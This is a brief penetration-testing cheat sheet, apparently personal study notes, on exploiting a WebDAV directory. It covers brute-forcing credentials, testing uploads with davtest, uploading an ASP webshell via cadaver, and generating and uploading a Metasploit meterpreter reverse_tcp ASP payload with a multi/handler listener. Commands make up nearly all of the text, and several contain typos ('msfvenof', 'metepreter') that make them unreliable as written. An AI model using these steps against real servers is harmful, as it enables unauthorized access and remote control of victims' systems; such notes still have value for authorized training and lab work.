`/webdav` is Potential interesting Folder (401 Unauthorized)
   
   - Nmap scan 
   - Brute Force the Username And Pass
   - Test by `davtest -auth bob:password123 -url http://0.0.0.0/webdav`  
   - Upload asp or other extension file `cadaver http://0.0.0.0/webdav`
     `put /usr/share/webshells/asp/webshell.asp
   - open the file in browser  
### Metasploit
msfvenof -p windows/metepreter/reverse_tcp LHOST=MyIP  LPORT=1234 -f asp >meterpeter.asp
cadaver `http://0.0.0.0/webdav`
	put /root/meterpreter.asp
service postgresql start &&msfconsole
	use multi/handler
		set payload windows/metepreter/reverse_tcp 
### OR `search iis upload`